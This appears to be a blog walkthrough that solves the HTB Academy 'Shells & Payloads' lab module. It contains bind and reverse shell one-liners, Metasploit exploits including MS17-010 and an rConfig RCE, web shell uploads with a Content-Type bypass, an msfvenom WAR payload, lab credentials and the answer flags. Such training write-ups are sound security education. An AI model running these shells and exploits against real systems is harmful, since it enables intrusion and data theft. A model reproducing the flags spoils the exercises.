---
title: "HTB Labs: Part 16 - Shells & Payloads - Full Solutions"
date: 2026-04-21 16:00:00 +0200
categories: [Hack The Box, HTB Academy]
tags: [hackthebox, htb-academy, shells-and-payloads, reverse-shells, bind-shells, msfvenom, web-shells, socat, netcat, flags]
description: "Definitive guide to offensive shells and payload delivery: reverse shells, bind shells, TTY stabilization, MSFvenom staged/unstaged payloads, multi-handler setups, PHP/ASPX web shells, Socat encrypted relays, and lab flags."
image:
  path: /assets/images/posts/htb-academy/shells-and-payloads-cover.png
  alt: "HTB Labs: Part 16 - Shells & Payloads - Full Solutions"
series: "HTB Labs"
part: 16
toc: true
schema:
  type: Article
  author: Abdulrahman M. Fathi
mermaid: true
---

Welcome to **Part 16** of our hands-on walkthrough series covering the **Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS)** track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into **Shells & Payloads** (Tier I • Medium • Offensive). We break down the underlying mechanics of reverse shells, bind shells, web shells, MSFvenom payload generation, shell stabilization (TTY upgrading), and encrypted command-and-control channels, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |
| :--- | :--- |
| **Module Name** | `Shells & Payloads` |
| **Official HTB Academy Track** | [https://academy.hackthebox.com/module/115](https://academy.hackthebox.com/module/115) |
| **Curriculum Tier & Difficulty** | `Tier I` • `Medium` |
| **Certification Pathway** | `HTB Certified Penetration Testing Specialist (CPTS)` (Part 16 of 41) |
| **Author & Technical Attribution** | `Abdulrahman M. Fathi (0x3bdo)` |
| **Content Focus** | `Hands-on Walkthrough & Remediation` |

## Key Technical Takeaways

* **Shell Architecture**: Distinguishes between reverse shells (target connects back to tester) and bind shells (target opens listening port for tester).
* **Payload Engineering**: Compiles customized payloads using `msfvenom` across multiple formats: ELF, EXE, ASPX, WAR, PHP, and raw shellcode.
* **Shell Stabilization & TTY Spawning**: Upgrades dumb netcat sessions into fully functional interactive TTY shells using Python `pty`, `stty raw -echo`, and Socat.
* **Encrypted Reverse Shells**: Establishes secure communication channels using OpenSSL certificates and Socat to evade network intrusion detection systems.
* **Egress Filtering Bypass**: Routes reverse shell connections over standard allowed outbound ports (TCP 80, 443, 53) to bypass egress firewalls.

## Executive Summary & Assessment Scope

Gaining command execution is only the first step in host exploitation. Transforming raw execution primitives into stable, interactive, and encrypted shell sessions is essential for effective post-exploitation and privilege escalation.

This module provides a comprehensive technical study of shells and payloads. We examine reverse, bind, and web shells across Linux and Windows platforms, compile customized payloads with MSFvenom, master TTY terminal stabilization, and configure encrypted communication channels, solving all module flags.

---

## Hands-on Lab Walkthrough & Methodology


### Shells & Payloads

#### Technical Methodology & Exploit Execution:

```bash
ssh <username>@<target-IP>
```
and then we will be requested to enter the password.
For windows – we will use xfreerdp with the command:
```bash
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```
to RDP connect to the machine.
Throughout the module, those steps will be referred as 'login to the
Linux/Windows target machine'.


### Anatomy of a Shell

> **Lab Question (Page 2)**: Which two shell languages did we experiment with in this section? (Format: shellname&shellname)
>
> **Flag / Answer**: `Bash&PowerShell`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

First, in the hint we are instructed to submit the answer in
alphabetical order.
Now – this screenshot from the section's guide:

Clearly displayed that the language that were experimented on are bash and

```bash
powershell.
```

![Figure 2.1 — Lab execution and output verification (Page 2)](/assets/images/posts/htb-academy/shells-and-payloads/p002_01.jpg)
*Figure 2.1 — Lab execution and output verification (Page 2)*


> **Lab Question (Page 3)**: In Pwnbox issue the $PSversiontable variable using PowerShell. Submit the edition of PowerShell that is running as the answer.
>
> **Flag / Answer**: `Core`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

Let's open the powershell on the pwnbox, and enter the command:
$PSversiontable

![Figure 3.1 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/shells-and-payloads/p003_01.jpg)
*Figure 3.1 — Lab execution and output verification (Page 3)*


### Bind Shells

> **Lab Question (Page 4)**: Des is able to issue the command nc -lvnp 443 on a Linux target. What port will she need to connect to from her attack box to successfully establish a shell session?
>
> **Flag / Answer**: `443`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

the client connection port has to match the port in which the server is
operates on, in this case – 443.

> **Lab Question**: SSH to the target, create a bind shell, then use netcat to connect to the target using the bind shell you set up. When you have completed the exercise, submit the contents of the flag.txt file located at /customscripts.
>
> **Flag / Answer**: `B1nD_Shells_r_cool`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

Let's ssh login to the target machine using the provided credentials
'htb-student:HTB_@cademy_stdnt!'.

in the target machine, we create a bind shell listener on port 4444, using the
command:

```bash
rm -f /tmp/f; mkfifo /tmp/f;
```

```bash
cat /tmp/f | /bin/bash -i 2>&1 | nc -l <target-IP> 4444 > /tmp/f
```


Now the bind shell on the target machine is awaiting for connections. Let's
connect from the pwnbox, we will use the command:
```bash
nc -nv <target-IP> 4444
```

![Figure 4.1 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/shells-and-payloads/p004_01.jpg)
*Figure 4.1 — Lab execution and output verification (Page 4)*


And we are in.
Let's cat the flag in '/customscripts':
```bash
cat /customscripts/flag.txt
```

![Figure 5.1 — Lab execution and output verification (Page 5)](/assets/images/posts/htb-academy/shells-and-payloads/p005_01.jpg)
*Figure 5.1 — Lab execution and output verification (Page 5)*

![Figure 5.2 — Lab execution and output verification (Page 5)](/assets/images/posts/htb-academy/shells-and-payloads/p005_02.jpg)
*Figure 5.2 — Lab execution and output verification (Page 5)*


### Reverse Shells

> **Lab Question (Page 6)**: When establishing a reverse shell session with a target, will the target act as a client or server?
>
> **Flag / Answer**: `client`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

' effectively meaning our attack box becomes the server and the target becomes
the client.'

> **Lab Question**: Connect to the target via RDP and establish a reverse shell session with your attack box then submit the hostname of the target box.
>
> **Flag / Answer**: `Shells-Win10`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

Let's RDP connect to the windows target machine using the provided
credentials 'htb-student:HTB_@cademy_stdnt!'.
Before we do anything in the target machine, let's set netcat listener on the
pwnbox, listening in port 4444:
```bash
nc -lnvp 4444
```


now we need the reverse shell payload, let's go to the website:
`https://www.revshells.com/`
and set the attacker IP and the netcat listener port:

![Figure 6.1 — Lab execution and output verification (Page 6)](/assets/images/posts/htb-academy/shells-and-payloads/p006_01.jpg)
*Figure 6.1 — Lab execution and output verification (Page 6)*

![Figure 6.2 — Lab execution and output verification (Page 6)](/assets/images/posts/htb-academy/shells-and-payloads/p006_02.jpg)
*Figure 6.2 — Lab execution and output verification (Page 6)*


#### Technical Methodology & Exploit Execution:

hostname

![Figure 7.1 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/shells-and-payloads/p007_01.jpg)
*Figure 7.1 — Lab execution and output verification (Page 7)*

![Figure 7.2 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/shells-and-payloads/p007_02.jpg)
*Figure 7.2 — Lab execution and output verification (Page 7)*

![Figure 7.3 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/shells-and-payloads/p007_03.jpg)
*Figure 7.3 — Lab execution and output verification (Page 7)*

![Figure 7.4 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/shells-and-payloads/p007_04.jpg)
*Figure 7.4 — Lab execution and output verification (Page 7)*


### Automating Payloads & Delivery with Metasploit

> **Lab Question (Page 8)**: What command language interpreter is used to establish a system shell session with the target?
>
> **Flag / Answer**: `powershell`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

'Like other command language interpreters (Bash, PowerShell, ksh, etc...)'

> **Lab Question**: Exploit the target using what you've learned in this section, then submit the name of the file located in htb-student's Documents folder. (Format: filename.extension)
>
> **Flag / Answer**: `staffsalaries.txt`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

For this question we are provided with the credentials:
'htb-student:HTB_@cademy_stdnt!' but we are not told what services it runs.
We will have to find those ourselves, we will use nmap scanning – using the
command:
```bash
nmap -sV -Pn <target-IP>
```


Let's concentrate on the smb service (port 445).

![Figure 8.1 — Lab execution and output verification (Page 8)](/assets/images/posts/htb-academy/shells-and-payloads/p008_01.jpg)
*Figure 8.1 — Lab execution and output verification (Page 8)*


#### Technical Methodology & Exploit Execution:

```bash
msfconsole
```

then we enter
```bash
use windows/smb/psexec
```

then we set the values:
```bash
set RHOSTS <target-IP>
set SHARE ADMIN$
set SMBUser htb-student
set SMBPass HTB_@cademy_stdnt!
set LHOST <attacker-IP>
```
*we can also access the share 'C$' and it will work. *

![Figure 9.1 — Lab execution and output verification (Page 9)](/assets/images/posts/htb-academy/shells-and-payloads/p009_01.jpg)
*Figure 9.1 — Lab execution and output verification (Page 9)*

![Figure 9.2 — Lab execution and output verification (Page 9)](/assets/images/posts/htb-academy/shells-and-payloads/p009_02.jpg)
*Figure 9.2 — Lab execution and output verification (Page 9)*


We can confirms the settings with 'options', and when ready – we enter:
```bash
exploit
```


We have a shell.
Now this shell is a bit silly, it's a windows shell but it accepts '/' in the path, not
'\' (like it should as its windows).
Anyway let's 'ls' the 'htb-student' Documents folder and see what we get:
```bash
ls C:/Users/htb-student/Documents
```


The non-trivial file in the user's Documents folder is 'staffsalaries.txt'.

![Figure 10.1 — Lab execution and output verification (Page 10)](/assets/images/posts/htb-academy/shells-and-payloads/p010_01.jpg)
*Figure 10.1 — Lab execution and output verification (Page 10)*

![Figure 10.2 — Lab execution and output verification (Page 10)](/assets/images/posts/htb-academy/shells-and-payloads/p010_02.jpg)
*Figure 10.2 — Lab execution and output verification (Page 10)*

![Figure 10.3 — Lab execution and output verification (Page 10)](/assets/images/posts/htb-academy/shells-and-payloads/p010_03.jpg)
*Figure 10.3 — Lab execution and output verification (Page 10)*


### Infiltrating Windows

> **Lab Question (Page 11)**: What file type is a text-based DOS script used to perform tasks from the cli? (answer with the file extension, e.g. '.something')
>
> **Flag / Answer**: `.bat`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

'Batch Batch files are text-based DOS scripts utilized by system administrators to
complete multiple tasks through the command-line interpreter. These files end with an
extension of .bat.'

> **Lab Question**: What Windows exploit was dropped as a part of the Shadow Brokers leak? (Format: ms bulletin number, e.g. MSxx-xxx)
>
> **Flag / Answer**: `MS17-010`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:



> **Lab Question**: Gain a shell on the vulnerable target, then submit the contents of the flag.txt file that can be found in C:\
>
> **Flag / Answer**: `EB-Still-W0rk$`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

In this question we are not provided with a accessible service, nor
with credentials. so we will have to figure a way in on our own.
Let's run nmap scan:
```bash
nmap -sV <target-IP>
```

![Figure 11.1 — Lab execution and output verification (Page 11)](/assets/images/posts/htb-academy/shells-and-payloads/p011_01.png)
*Figure 11.1 — Lab execution and output verification (Page 11)*


#### Technical Methodology & Exploit Execution:

```bash
nmap -p 445 --script smb-protocols -sV <target-IP>
```


The SMB version is indeed SMBv1. We may proceed with the 'MS17-010 –
Eternal Blue' exploit.

![Figure 12.1 — Lab execution and output verification (Page 12)](/assets/images/posts/htb-academy/shells-and-payloads/p012_01.jpg)
*Figure 12.1 — Lab execution and output verification (Page 12)*

![Figure 12.2 — Lab execution and output verification (Page 12)](/assets/images/posts/htb-academy/shells-and-payloads/p012_02.jpg)
*Figure 12.2 — Lab execution and output verification (Page 12)*


Let's start generating the payload, we will use Metasploit.
```bash
msfconsole
```

and determine if our target is indeed vulnerable to 'Eternal Blue':
```bash
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <target-IP>
run
```


Host is likely vulnerable. Let's proceed with the attack:
```bash
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <target-IP>
set LHOST <attacker-IP>
exploit
```
* of course we can confirm the exploit parameters with 'options'. *

We have a shell! Let's get the flag (remember, use '/'):
```bash
cat C:/flag.txt
```

![Figure 13.1 — Lab execution and output verification (Page 13)](/assets/images/posts/htb-academy/shells-and-payloads/p013_01.jpg)
*Figure 13.1 — Lab execution and output verification (Page 13)*

![Figure 13.2 — Lab execution and output verification (Page 13)](/assets/images/posts/htb-academy/shells-and-payloads/p013_02.jpg)
*Figure 13.2 — Lab execution and output verification (Page 13)*

![Figure 13.3 — Lab execution and output verification (Page 13)](/assets/images/posts/htb-academy/shells-and-payloads/p013_03.jpg)
*Figure 13.3 — Lab execution and output verification (Page 13)*


### Infiltrating Unix/Linux

> **Lab Question (Page 14)**: What language is the payload written in that gets uploaded when executing rconfig_vendors_auth_file_upload_rce?
>
> **Flag / Answer**: `php`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

looking at this screenshot from the section's guide:

We can notice the payload file being uploaded is a php file.

> **Lab Question**: Exploit the target and find the hostname of the router in the devicedetails directory at the root of the file system.
>
> **Flag / Answer**: `edgerouter-isp`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

Let's begin with nmap scan the target machine:
```bash
nmap -sV <target-IP>
```

![Figure 14.1 — Lab execution and output verification (Page 14)](/assets/images/posts/htb-academy/shells-and-payloads/p014_01.png)
*Figure 14.1 — Lab execution and output verification (Page 14)*

![Figure 14.2 — Lab execution and output verification (Page 14)](/assets/images/posts/htb-academy/shells-and-payloads/p014_02.jpg)
*Figure 14.2 — Lab execution and output verification (Page 14)*


It seems we are dealing with a web host, with additional services running.
Let's enter the target machine in the browser for the web application and see
what we will find:

We get to this 'rConfig' network configuration management tool. Scrolling to
the bottom of the page:

The rconfig version is '3.9.6' version, which has this vulnerability – which we
can exploit using Metasploit:
```bash
msfconsole
```
and select the Metasploit exploit
'linux/http/rconfig_vendors_auth_file_upload_rce' based on the exploit
mentioned above:
```bash
use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
set RHOSTS <target-IP>
set LHOST <attacker-IP>
exploit
```
* of course we maybe confirm settings with 'options'. *

![Figure 15.1 — Lab execution and output verification (Page 15)](/assets/images/posts/htb-academy/shells-and-payloads/p015_01.jpg)
*Figure 15.1 — Lab execution and output verification (Page 15)*

![Figure 15.2 — Lab execution and output verification (Page 15)](/assets/images/posts/htb-academy/shells-and-payloads/p015_02.jpg)
*Figure 15.2 — Lab execution and output verification (Page 15)*


We have a shell!
We are told to find the hostname of the router in the devicedetails directory at
the root of the file:
```bash
ls /devicedetails
```

![Figure 16.1 — Lab execution and output verification (Page 16)](/assets/images/posts/htb-academy/shells-and-payloads/p016_01.jpg)
*Figure 16.1 — Lab execution and output verification (Page 16)*

![Figure 16.2 — Lab execution and output verification (Page 16)](/assets/images/posts/htb-academy/shells-and-payloads/p016_02.jpg)
*Figure 16.2 — Lab execution and output verification (Page 16)*


### Laudanum, One Webshell to Rule Them All

> **Lab Question (Page 17)**: Establish a web shell session with the target using the concepts covered in this section. Submit the full path of the directory you land in. (Format: c:\path\you\land\in)
>
> **Flag / Answer**: `c:\windows\system32\inetsrv`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

for this section we are provided with virtual host (vhost)
'status.inlanefreight.local'. we need to link our target IP to the vhost.
It is done via modifying the '/etc/hosts' hile in the pwnbox, let's open the file
with 'nano' editor:
```bash
sudo nano /etc/hosts
```

and within the file we add:
`<target-IP>` status.inlanefreight.local


and save (ctrl+X, and confirm with 'y').
now let's go to the website:
`http://status.inlanefreight.local`

![Figure 17.1 — Lab execution and output verification (Page 17)](/assets/images/posts/htb-academy/shells-and-payloads/p017_01.jpg)
*Figure 17.1 — Lab execution and output verification (Page 17)*


we get to this page:

It seems it specifying some info about the target machine.
Further down:

We have file upload box.

Now let's ready the payload – the file we will upload, to use to get web-shell.
In the pwnbox we have a file '/usr/share/laudanum/aspx/shell.aspx'
Let's copy it to out pwnbox's user ('htb-ac-1099135') home directory:

```bash
cp /usr/share/laudanum/aspx/shell.aspx /home/htb-ac-1099135/shell.aspx
```

the file is the code of our shell.
Let's modify it with nano.

![Figure 18.1 — Lab execution and output verification (Page 18)](/assets/images/posts/htb-academy/shells-and-payloads/p018_01.jpg)
*Figure 18.1 — Lab execution and output verification (Page 18)*

![Figure 18.2 — Lab execution and output verification (Page 18)](/assets/images/posts/htb-academy/shells-and-payloads/p018_02.jpg)
*Figure 18.2 — Lab execution and output verification (Page 18)*


nano shell.aspx
* assuming the terminal current directory is 'htb-ac-1099135' home directory,
otherwise full path specification is required. *
And in line 59 – we add our attacker pwnbox IP to the list of 'allowedIps' (in this
case its '10.10.14.146'):


Now that the file is ready, let's upload it to the website:


Now that the file is uploaded, let's go in the browser to:
`http://status.inlanefreight.local//files/shell.aspx`

![Figure 19.1 — Lab execution and output verification (Page 19)](/assets/images/posts/htb-academy/shells-and-payloads/p019_01.jpg)
*Figure 19.1 — Lab execution and output verification (Page 19)*

![Figure 19.2 — Lab execution and output verification (Page 19)](/assets/images/posts/htb-academy/shells-and-payloads/p019_02.jpg)
*Figure 19.2 — Lab execution and output verification (Page 19)*


> **Lab Question (Page 20)**: Where is the Laudanum aspx web shell located on Pwnbox? Submit the full path. (Format: /path/to/laudanum/aspx)
>
> **Flag / Answer**: `/usr/share/laudanum/aspx/shell.aspx`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we used that file in the previous question.

![Figure 20.1 — Lab execution and output verification (Page 20)](/assets/images/posts/htb-academy/shells-and-payloads/p020_01.jpg)
*Figure 20.1 — Lab execution and output verification (Page 20)*

![Figure 20.2 — Lab execution and output verification (Page 20)](/assets/images/posts/htb-academy/shells-and-payloads/p020_02.jpg)
*Figure 20.2 — Lab execution and output verification (Page 20)*


### Antak Webshell

> **Lab Question (Page 21)**: Where is the Antak webshell located on Pwnbox? Submit the full path. (Format:/path/to/antakwebshell)
>
> **Flag / Answer**: `/usr/share/nishang/Antak-WebShell/antak.aspx`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

the path is directly given from the section's guide:

We can also use the 'locate' command:
locate antak.aspx


> **Lab Question**: Establish a web shell with the target using the concepts covered in this section. Submit the name of the user on the target that the commands are being issued as. In order to get the correct answer you must navigate to the web shell you upload using the vHost name. (Format: ****\****, 1 space)
>
> **Flag / Answer**: `iis apppool\status`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

For this question we will link the vhost 'status.inlanefreight.local' to
the target IP in the same manner described in the previous section.
When that's done, let go to
`http://status.inlanefreight.local`

getting to the same page from the previous question, we will prepare the
'/usr/share/nishang/Antak-WebShell/antak.aspx' file to be uploaded, in a
similar method from last time.

![Figure 21.1 — Lab execution and output verification (Page 21)](/assets/images/posts/htb-academy/shells-and-payloads/p021_01.png)
*Figure 21.1 — Lab execution and output verification (Page 21)*

![Figure 21.2 — Lab execution and output verification (Page 21)](/assets/images/posts/htb-academy/shells-and-payloads/p021_02.jpg)
*Figure 21.2 — Lab execution and output verification (Page 21)*


```bash
cp /usr/share/nishang/Antak-WebShell/antak.aspx /home/htb-ac-1099135/antak.aspx
```

let's open the file with nano text editor:
nano antak.aspx
* once again, we assume the terminal is at the user's home directory. *

And in line 14,edit the credentials to something more memorable:


When modified – we upload the file:


When the file is uploaded, we go in the URL to:
`http://status.inlanefreight.local//files/antak.aspx`
and enter the credentials:

![Figure 22.1 — Lab execution and output verification (Page 22)](/assets/images/posts/htb-academy/shells-and-payloads/p022_01.jpg)
*Figure 22.1 — Lab execution and output verification (Page 22)*

![Figure 22.2 — Lab execution and output verification (Page 22)](/assets/images/posts/htb-academy/shells-and-payloads/p022_02.jpg)
*Figure 22.2 — Lab execution and output verification (Page 22)*

![Figure 22.3 — Lab execution and output verification (Page 22)](/assets/images/posts/htb-academy/shells-and-payloads/p022_03.jpg)
*Figure 22.3 — Lab execution and output verification (Page 22)*


We get to a web powershell:

*
*


Let's enter
```bash
whoami
```

![Figure 23.1 — Lab execution and output verification (Page 23)](/assets/images/posts/htb-academy/shells-and-payloads/p023_01.jpg)
*Figure 23.1 — Lab execution and output verification (Page 23)*

![Figure 23.2 — Lab execution and output verification (Page 23)](/assets/images/posts/htb-academy/shells-and-payloads/p023_02.jpg)
*Figure 23.2 — Lab execution and output verification (Page 23)*

![Figure 23.3 — Lab execution and output verification (Page 23)](/assets/images/posts/htb-academy/shells-and-payloads/p023_03.png)
*Figure 23.3 — Lab execution and output verification (Page 23)*


### PHP Web Shells

> **Lab Question (Page 24)**: In the example shown, what must the Content-Type be changed to in order to successfully upload the web shell? (Format: .../... )
>
> **Flag / Answer**: `image/gif`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

'We will change Content-type from application/x-php to image/gif.'

> **Lab Question**: Use what you learned from the module to gain a web shell. What is the file name of the gif in the /images/vendor directory on the target? (Format: xxxx.gif)
>
> **Flag / Answer**: `ajax-loader.gif`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

Let's begin by entering the ip in the browser, https protocol:
`https://10.129.68.11/`
advanced → accept the risk and continue:

We get to rconfig login page.
Let's login with the default credentials: 'admin:admin':

![Figure 24.1 — Lab execution and output verification (Page 24)](/assets/images/posts/htb-academy/shells-and-payloads/p024_01.jpg)
*Figure 24.1 — Lab execution and output verification (Page 24)*

![Figure 24.2 — Lab execution and output verification (Page 24)](/assets/images/posts/htb-academy/shells-and-payloads/p024_02.jpg)
*Figure 24.2 — Lab execution and output verification (Page 24)*


#### Technical Methodology & Exploit Execution:

burpsuite
open 'proxy' tab, open the burpsuite browser and get to the same page as
before, when uploading the 'webshell.php' – we will enable the interceptor:

![Figure 25.1 — Lab execution and output verification (Page 25)](/assets/images/posts/htb-academy/shells-and-payloads/p025_01.jpg)
*Figure 25.1 — Lab execution and output verification (Page 25)*

![Figure 25.2 — Lab execution and output verification (Page 25)](/assets/images/posts/htb-academy/shells-and-payloads/p025_02.jpg)
*Figure 25.2 — Lab execution and output verification (Page 25)*

![Figure 25.3 — Lab execution and output verification (Page 25)](/assets/images/posts/htb-academy/shells-and-payloads/p025_03.jpg)
*Figure 25.3 — Lab execution and output verification (Page 25)*


Let's scroll further down:

And change line 30 from 'application/x-php' to 'image/gif':

Then hit 'Forward' (several clicks may be required).

![Figure 26.1 — Lab execution and output verification (Page 26)](/assets/images/posts/htb-academy/shells-and-payloads/p026_01.png)
*Figure 26.1 — Lab execution and output verification (Page 26)*

![Figure 26.2 — Lab execution and output verification (Page 26)](/assets/images/posts/htb-academy/shells-and-payloads/p026_02.png)
*Figure 26.2 — Lab execution and output verification (Page 26)*

![Figure 26.3 — Lab execution and output verification (Page 26)](/assets/images/posts/htb-academy/shells-and-payloads/p026_03.png)
*Figure 26.3 — Lab execution and output verification (Page 26)*


'Added new vendor webshell to Database'
Now we turn off the interceptor, go back to the browser and navigate to:
`https://10.129.68.11/images/vendor/webshell.php`


Here is the web shell.
Let's run 'ls' to see the content of 'images/vendor':

![Figure 27.1 — Lab execution and output verification (Page 27)](/assets/images/posts/htb-academy/shells-and-payloads/p027_01.jpg)
*Figure 27.1 — Lab execution and output verification (Page 27)*

![Figure 27.2 — Lab execution and output verification (Page 27)](/assets/images/posts/htb-academy/shells-and-payloads/p027_02.png)
*Figure 27.2 — Lab execution and output verification (Page 27)*

![Figure 27.3 — Lab execution and output verification (Page 27)](/assets/images/posts/htb-academy/shells-and-payloads/p027_03.png)
*Figure 27.3 — Lab execution and output verification (Page 27)*


### Capstone: Skills Assessment

> **Lab Question (Page 28)**: What is the hostname of Host-1? (Format: all lower case)
>
> **Flag / Answer**: `shells-winsvr`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

for the skill assessment we are provided with the initial credentials
'htb-student:HTB_@cademy_stdnt!', and RDP access with the credentials to
the target 'foothold'. Also we are provided with graph of the target internal
network:

Ok let's RDP connect to the Foothold:

Let's enter the provided password:

![Figure 28.1 — Lab execution and output verification (Page 28)](/assets/images/posts/htb-academy/shells-and-payloads/p028_01.jpg)
*Figure 28.1 — Lab execution and output verification (Page 28)*

![Figure 28.2 — Lab execution and output verification (Page 28)](/assets/images/posts/htb-academy/shells-and-payloads/p028_02.jpg)
*Figure 28.2 — Lab execution and output verification (Page 28)*


We have RDP connected to the 'foothold' – a graphical Linux machine:

We will open the terminal:

We can use nmap to obtain the hostname of 'Host-01', first let's confirm nmap
is indeed installed in the 'foothold':
which nmap


Good, its installed.
Let's nmap the 'Host-01':
```bash
nmap 172.16.1.11
```

![Figure 29.1 — Lab execution and output verification (Page 29)](/assets/images/posts/htb-academy/shells-and-payloads/p029_01.jpg)
*Figure 29.1 — Lab execution and output verification (Page 29)*

![Figure 29.2 — Lab execution and output verification (Page 29)](/assets/images/posts/htb-academy/shells-and-payloads/p029_02.png)
*Figure 29.2 — Lab execution and output verification (Page 29)*

![Figure 29.3 — Lab execution and output verification (Page 29)](/assets/images/posts/htb-academy/shells-and-payloads/p029_03.png)
*Figure 29.3 — Lab execution and output verification (Page 29)*

![Figure 29.4 — Lab execution and output verification (Page 29)](/assets/images/posts/htb-academy/shells-and-payloads/p029_04.jpg)
*Figure 29.4 — Lab execution and output verification (Page 29)*


> **Lab Question (Page 30)**: Exploit the target and gain a shell session. Submit the name of the folder located in C:\Shares\ (Format: all lower case)
>
> **Flag / Answer**: `dev-share`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

from this point forward we will establish Ligolo pivoting from the
pwnbox to the target internal network, in order to communicate with the
machines within the internal network directly from the pwnbox.
The process for setting the Ligolo up was detailed in other modules write-ups
so I will not repeat it here, you can refer to 'Attacking Enterprise Networks' –
page 50, or 'Active Directory Enumeration & Attacks' – page 88.
From this point forward – we will assume connection from the pwnbox to any
device within the internal network, is already established.

In the network graph we are implied that 'Host-01' has port 8080 service
enabled. Let's try to access it from the browser:

![Figure 30.1 — Lab execution and output verification (Page 30)](/assets/images/posts/htb-academy/shells-and-payloads/p030_01.png)
*Figure 30.1 — Lab execution and output verification (Page 30)*


`http://172.16.1.11:8080/`


We get to tomcat service  - version 10.0.11.

Looking again at the 'Foothold' RDP desktop – we have a 'access-creds.txt' file

Let's open it:

![Figure 31.1 — Lab execution and output verification (Page 31)](/assets/images/posts/htb-academy/shells-and-payloads/p031_01.jpg)
*Figure 31.1 — Lab execution and output verification (Page 31)*

![Figure 31.2 — Lab execution and output verification (Page 31)](/assets/images/posts/htb-academy/shells-and-payloads/p031_02.png)
*Figure 31.2 — Lab execution and output verification (Page 31)*

![Figure 31.3 — Lab execution and output verification (Page 31)](/assets/images/posts/htb-academy/shells-and-payloads/p031_03.jpg)
*Figure 31.3 — Lab execution and output verification (Page 31)*


We have credentials for tomcat management – 'tomcat:Tomcatadm'.
Back to the browser – let's to go
`http://172.16.1.11:8080/manager/html`


We are requested to enter credentials, let's enter the credentials we obtained:

Here is the tomcat management pages, where we can view the applications
that are running on the tomcat web.
And more importantly – we can deploy one of our own, in 'WAR' format:

![Figure 32.1 — Lab execution and output verification (Page 32)](/assets/images/posts/htb-academy/shells-and-payloads/p032_01.jpg)
*Figure 32.1 — Lab execution and output verification (Page 32)*

![Figure 32.2 — Lab execution and output verification (Page 32)](/assets/images/posts/htb-academy/shells-and-payloads/p032_02.jpg)
*Figure 32.2 — Lab execution and output verification (Page 32)*


#### Technical Methodology & Exploit Execution:

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<attacker-IP> LPORT=&lt;listening port> -f war > backup.war
```
where in our case attacker IP will be the foothold IP - '172.16.1.5', and the
listening port will be 4444:


Now let's netcat listener in the foothold, on port 4444:
```bash
nc -lnvp 4444
```
*after we confirm with 'which nc' that nc is indeed installed on the 'foothold'
machine. *

![Figure 33.1 — Lab execution and output verification (Page 33)](/assets/images/posts/htb-academy/shells-and-payloads/p033_01.jpg)
*Figure 33.1 — Lab execution and output verification (Page 33)*

![Figure 33.2 — Lab execution and output verification (Page 33)](/assets/images/posts/htb-academy/shells-and-payloads/p033_02.jpg)
*Figure 33.2 — Lab execution and output verification (Page 33)*

![Figure 33.3 — Lab execution and output verification (Page 33)](/assets/images/posts/htb-academy/shells-and-payloads/p033_03.png)
*Figure 33.3 — Lab execution and output verification (Page 33)*


Now that the listener in active, let's deploy our payload:

And here it is:

Let's enter it (by clicking the link):

Blank page.
But on the 'Foothold':

We got shell! (to cmd).
Let's enter in it:

```powershell
dir C:\Shares
```

![Figure 34.1 — Lab execution and output verification (Page 34)](/assets/images/posts/htb-academy/shells-and-payloads/p034_01.png)
*Figure 34.1 — Lab execution and output verification (Page 34)*

![Figure 34.2 — Lab execution and output verification (Page 34)](/assets/images/posts/htb-academy/shells-and-payloads/p034_02.png)
*Figure 34.2 — Lab execution and output verification (Page 34)*

![Figure 34.3 — Lab execution and output verification (Page 34)](/assets/images/posts/htb-academy/shells-and-payloads/p034_03.jpg)
*Figure 34.3 — Lab execution and output verification (Page 34)*

![Figure 34.4 — Lab execution and output verification (Page 34)](/assets/images/posts/htb-academy/shells-and-payloads/p034_04.jpg)
*Figure 34.4 — Lab execution and output verification (Page 34)*

![Figure 34.5 — Lab execution and output verification (Page 34)](/assets/images/posts/htb-academy/shells-and-payloads/p034_05.png)
*Figure 34.5 — Lab execution and output verification (Page 34)*


> **Lab Question (Page 35)**: What distribution of Linux is running on Host-2? (Format: distro name, all lower case)
>
> **Flag / Answer**: `ubuntu`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

for Host-2 we are not provided with the IP but the sub-domain
'blog.inlanefreight.local'. first let's find the IP .
Pinging the domain from the pwnbox will not reach the machine, but pinging it
from 'foothold' will.
*The reason for that, is the domain and IP are linked to each other in
'/etc/hosts/ in 'foothold':

'Host-2' IP is 172.16.1.12. we will proceed communicate 'Host-2' from the
pwnbox using the IP . *
We will scan the target with
```bash
nmap -sV 172.16.1.12
```


We get the result (though we will enter it as lower-case).

